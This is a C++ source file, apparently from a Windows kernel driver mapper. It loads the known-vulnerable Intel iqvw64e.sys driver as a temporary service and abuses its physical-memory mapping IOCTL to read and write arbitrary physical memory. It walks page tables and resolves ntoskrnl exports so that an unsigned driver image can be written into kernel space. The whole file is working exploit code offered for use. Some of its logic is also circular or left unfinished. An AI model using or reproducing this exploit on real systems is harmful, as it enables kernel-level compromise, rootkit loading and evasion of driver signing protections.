/*
 * intel_driver.cpp — iqvw64e.sys exploit implementation
 *
 * Loads the vulnerable Intel driver as a temporary service, uses its
 * physical memory mapping IOCTL to read/write arbitrary physical memory.
 * This allows us to walk page tables, resolve kernel exports, and
 * ultimately write our driver image into kernel space.
 */

#include "intel_driver.h"
#include <winternl.h>
#include <iostream>
#include <vector>

#pragma comment(lib, "ntdll.lib")

namespace intel_driver {

    static HANDLE  g_driver_handle = INVALID_HANDLE_VALUE;
    static SC_HANDLE g_service_handle = nullptr;
    static std::wstring g_service_name = L"iqvw64e";

    bool Load(const std::wstring& driver_path)
    {
        // Open SCM
        SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CREATE_SERVICE);
        if (!scm) {
            std::cerr << "[!] Failed to open SCM: " << GetLastError() << std::endl;
            return false;
        }

        // Delete any existing service with same name (leftover from previous run)
        SC_HANDLE existing = OpenServiceW(scm, g_service_name.c_str(), SERVICE_ALL_ACCESS);
        if (existing) {
            SERVICE_STATUS ss;
            ControlService(existing, SERVICE_CONTROL_STOP, &ss);
            DeleteService(existing);
            CloseServiceHandle(existing);
            Sleep(500);
        }

        // Create service for the vulnerable driver
        g_service_handle = CreateServiceW(
            scm,
            g_service_name.c_str(),
            g_service_name.c_str(),
            SERVICE_ALL_ACCESS,
            SERVICE_KERNEL_DRIVER,
            SERVICE_DEMAND_START,
            SERVICE_ERROR_IGNORE,
            driver_path.c_str(),
            nullptr, nullptr, nullptr, nullptr, nullptr
        );

        CloseServiceHandle(scm);

        if (!g_service_handle) {
            std::cerr << "[!] Failed to create service: " << GetLastError() << std::endl;
            return false;
        }

        // Start the driver
        if (!StartServiceW(g_service_handle, 0, nullptr)) {
            DWORD err = GetLastError();
            if (err != ERROR_SERVICE_ALREADY_RUNNING) {
                std::cerr << "[!] Failed to start driver: " << err << std::endl;
                DeleteService(g_service_handle);
                CloseServiceHandle(g_service_handle);
                return false;
            }
        }

        // Open device handle
        g_driver_handle = CreateFileW(
            L"\\\\.\\Nal",
            GENERIC_READ | GENERIC_WRITE,
            0,
            nullptr,
            OPEN_EXISTING,
            FILE_ATTRIBUTE_NORMAL,
            nullptr
        );

        if (g_driver_handle == INVALID_HANDLE_VALUE) {
            std::cerr << "[!] Failed to open driver device: " << GetLastError() << std::endl;
            Unload();
            return false;
        }

        std::cout << "[+] Intel driver loaded successfully" << std::endl;
        return true;
    }

    bool Unload()
    {
        if (g_driver_handle != INVALID_HANDLE_VALUE) {
            CloseHandle(g_driver_handle);
            g_driver_handle = INVALID_HANDLE_VALUE;
        }

        if (g_service_handle) {
            SERVICE_STATUS ss;
            ControlService(g_service_handle, SERVICE_CONTROL_STOP, &ss);
            DeleteService(g_service_handle);
            CloseServiceHandle(g_service_handle);
            g_service_handle = nullptr;
        }

        std::cout << "[+] Intel driver unloaded and cleaned" << std::endl;
        return true;
    }

    HANDLE GetHandle()
    {
        return g_driver_handle;
    }

    uint64_t MapPhysical(uint64_t physical_address, size_t size)
    {
        if (g_driver_handle == INVALID_HANDLE_VALUE)
            return 0;

        MAP_PHYSICAL_REQUEST req = {};
        req.section_offset = physical_address;
        req.view_size      = size;
        req.mapped_address = 0;

        DWORD bytes_returned = 0;
        if (!DeviceIoControl(
                g_driver_handle,
                IOCTL_MAP_PHYSICAL,
                &req, sizeof(req),
                &req, sizeof(req),
                &bytes_returned, nullptr))
        {
            return 0;
        }

        return req.mapped_address;
    }

    bool UnmapPhysical(uint64_t mapped_address, size_t size)
    {
        if (g_driver_handle == INVALID_HANDLE_VALUE)
            return false;

        MAP_PHYSICAL_REQUEST req = {};
        req.mapped_address = mapped_address;
        req.view_size      = size;

        DWORD bytes_returned = 0;
        return DeviceIoControl(
            g_driver_handle,
            IOCTL_UNMAP_PHYSICAL,
            &req, sizeof(req),
            &req, sizeof(req),
            &bytes_returned, nullptr
        ) != FALSE;
    }

    bool ReadPhysicalMemory(uint64_t physical_address, void* buffer, size_t size)
    {
        if (!buffer || size == 0)
            return false;

        uint64_t mapped = MapPhysical(physical_address, size);
        if (!mapped)
            return false;

        memcpy(buffer, reinterpret_cast<void*>(mapped), size);
        UnmapPhysical(mapped, size);
        return true;
    }

    bool WritePhysicalMemory(uint64_t physical_address, const void* buffer, size_t size)
    {
        if (!buffer || size == 0)
            return false;

        uint64_t mapped = MapPhysical(physical_address, size);
        if (!mapped)
            return false;

        memcpy(reinterpret_cast<void*>(mapped), buffer, size);
        UnmapPhysical(mapped, size);
        return true;
    }

    // Walk page tables to translate virtual → physical
    uint64_t VirtualToPhysical(uint64_t directory_base, uint64_t virtual_address)
    {
        // PML4 entry
        uint64_t pml4_index = (virtual_address >> 39) & 0x1FF;
        uint64_t pml4e = 0;
        ReadPhysicalMemory(directory_base + pml4_index * 8, &pml4e, sizeof(pml4e));
        if (!(pml4e & 1)) return 0;

        // PDPT entry
        uint64_t pdpt_base  = pml4e & 0xFFFFFFFFFF000ULL;
        uint64_t pdpt_index = (virtual_address >> 30) & 0x1FF;
        uint64_t pdpte = 0;
        ReadPhysicalMemory(pdpt_base + pdpt_index * 8, &pdpte, sizeof(pdpte));
        if (!(pdpte & 1)) return 0;

        // 1GB page?
        if (pdpte & 0x80)
            return (pdpte & 0xFFFFC0000000ULL) + (virtual_address & 0x3FFFFFFFULL);

        // PD entry
        uint64_t pd_base  = pdpte & 0xFFFFFFFFFF000ULL;
        uint64_t pd_index = (virtual_address >> 21) & 0x1FF;
        uint64_t pde = 0;
        ReadPhysicalMemory(pd_base + pd_index * 8, &pde, sizeof(pde));
        if (!(pde & 1)) return 0;

        // 2MB page?
        if (pde & 0x80)
            return (pde & 0xFFFFFFFE00000ULL) + (virtual_address & 0x1FFFFFULL);

        // PT entry
        uint64_t pt_base  = pde & 0xFFFFFFFFFF000ULL;
        uint64_t pt_index = (virtual_address >> 12) & 0x1FF;
        uint64_t pte = 0;
        ReadPhysicalMemory(pt_base + pt_index * 8, &pte, sizeof(pte));
        if (!(pte & 1)) return 0;

        return (pte & 0xFFFFFFFFFF000ULL) + (virtual_address & 0xFFFULL);
    }

    uint64_t GetDirectoryTableBase()
    {
        // Read CR3 from KPROCESS of System process (PID 4)
        // KPROCESS.DirectoryTableBase is at offset 0x28 on modern Windows
        // System process EPROCESS is at a known location from kernel base

        uint64_t ntoskrnl = GetKernelModuleBase("ntoskrnl.exe");
        if (!ntoskrnl) return 0;

        // Read PsInitialSystemProcess pointer
        uint64_t ps_initial = GetKernelExport(ntoskrnl, "PsInitialSystemProcess");
        if (!ps_initial) return 0;

        uint64_t system_eprocess = 0;
        // Need to read the pointer at PsInitialSystemProcess using physical memory
        // This requires knowing ntoskrnl's physical base, which we get from its virtual address
        // For simplicity, we use the known CR3 from the IDT approach

        // Alternative: read CR3 directly from processor control block
        // On Windows 10/11, KUSER_SHARED_DATA is at 0xFFFFF78000000000
        // But we can also just iterate physical memory for the system process

        // Pragmatic approach: scan for system EPROCESS in low physical memory
        // The System process (PID 4) has a predictable UniqueProcessId at offset 0x440 (Win11)
        constexpr uint64_t EPROCESS_PID_OFFSET = 0x440;  // Windows 11
        constexpr uint64_t EPROCESS_DTB_OFFSET = 0x28;

        for (uint64_t phys = 0x100000; phys < 0x10000000; phys += 0x1000) {
            uint64_t pid = 0;
            if (ReadPhysicalMemory(phys + EPROCESS_PID_OFFSET, &pid, sizeof(pid))) {
                if (pid == 4) {  // System process
                    uint64_t dtb = 0;
                    ReadPhysicalMemory(phys + EPROCESS_DTB_OFFSET, &dtb, sizeof(dtb));
                    if (dtb > 0 && (dtb & 0xFFF) == 0) {
                        return dtb;
                    }
                }
            }
        }

        return 0;
    }

    uint64_t GetKernelModuleBase(const char* module_name)
    {
        // Use NtQuerySystemInformation to enumerate loaded kernel modules
        typedef NTSTATUS(NTAPI* NtQuerySystemInformation_t)(
            ULONG SystemInformationClass,
            PVOID SystemInformation,
            ULONG SystemInformationLength,
            PULONG ReturnLength
        );

        auto NtQuerySystemInformation = reinterpret_cast<NtQuerySystemInformation_t>(
            GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation")
        );

        if (!NtQuerySystemInformation)
            return 0;

        // SystemModuleInformation = 11
        ULONG needed = 0;
        NtQuerySystemInformation(11, nullptr, 0, &needed);
        if (needed == 0) return 0;

        std::vector<uint8_t> buffer(needed + 0x1000);
        NTSTATUS status = NtQuerySystemInformation(11, buffer.data(), (ULONG)buffer.size(), &needed);
        if (status != 0) return 0;

        // Parse RTL_PROCESS_MODULES
        struct RTL_PROCESS_MODULE_INFORMATION {
            HANDLE Section;
            PVOID  MappedBase;
            PVOID  ImageBase;
            ULONG  ImageSize;
            ULONG  Flags;
            USHORT LoadOrderIndex;
            USHORT InitOrderIndex;
            USHORT LoadCount;
            USHORT OffsetToFileName;
            UCHAR  FullPathName[256];
        };

        struct RTL_PROCESS_MODULES {
            ULONG NumberOfModules;
            RTL_PROCESS_MODULE_INFORMATION Modules[1];
        };

        auto* modules = reinterpret_cast<RTL_PROCESS_MODULES*>(buffer.data());
        for (ULONG i = 0; i < modules->NumberOfModules; i++) {
            auto& mod = modules->Modules[i];
            const char* name = reinterpret_cast<const char*>(
                mod.FullPathName + mod.OffsetToFileName
            );

            if (_stricmp(name, module_name) == 0) {
                return reinterpret_cast<uint64_t>(mod.ImageBase);
            }
        }

        return 0;
    }

    uint64_t GetKernelExport(uint64_t module_base, const char* function_name)
    {
        if (!module_base || !function_name) return 0;

        // Read DOS header
        IMAGE_DOS_HEADER dos = {};
        ReadPhysicalMemory(
            VirtualToPhysical(GetDirectoryTableBase(), module_base),
            &dos, sizeof(dos)
        );

        if (dos.e_magic != IMAGE_DOS_SIGNATURE) return 0;

        // Read NT headers
        IMAGE_NT_HEADERS64 nt = {};
        uint64_t nt_addr = module_base + dos.e_lfanew;
        ReadPhysicalMemory(
            VirtualToPhysical(GetDirectoryTableBase(), nt_addr),
            &nt, sizeof(nt)
        );

        if (nt.Signature != IMAGE_NT_SIGNATURE) return 0;

        // Get export directory
        auto& export_dir = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
        if (export_dir.VirtualAddress == 0) return 0;

        IMAGE_EXPORT_DIRECTORY exports = {};
        uint64_t export_addr = module_base + export_dir.VirtualAddress;
        uint64_t dtb = GetDirectoryTableBase();
        ReadPhysicalMemory(
            VirtualToPhysical(dtb, export_addr),
            &exports, sizeof(exports)
        );

        // Walk export name table
        for (DWORD i = 0; i < exports.NumberOfNames; i++) {
            // Read name RVA
            DWORD name_rva = 0;
            ReadPhysicalMemory(
                VirtualToPhysical(dtb, module_base + exports.AddressOfNames + i * 4),
                &name_rva, sizeof(name_rva)
            );

            // Read name string
            char name[256] = {};
            ReadPhysicalMemory(
                VirtualToPhysical(dtb, module_base + name_rva),
                name, sizeof(name) - 1
            );

            if (strcmp(name, function_name) == 0) {
                // Get ordinal
                WORD ordinal = 0;
                ReadPhysicalMemory(
                    VirtualToPhysical(dtb, module_base + exports.AddressOfNameOrdinals + i * 2),
                    &ordinal, sizeof(ordinal)
                );

                // Get function RVA
                DWORD func_rva = 0;
                ReadPhysicalMemory(
                    VirtualToPhysical(dtb, module_base + exports.AddressOfFunctions + ordinal * 4),
                    &func_rva, sizeof(func_rva)
                );

                return module_base + func_rva;
            }
        }

        return 0;
    }

} // namespace intel_driver
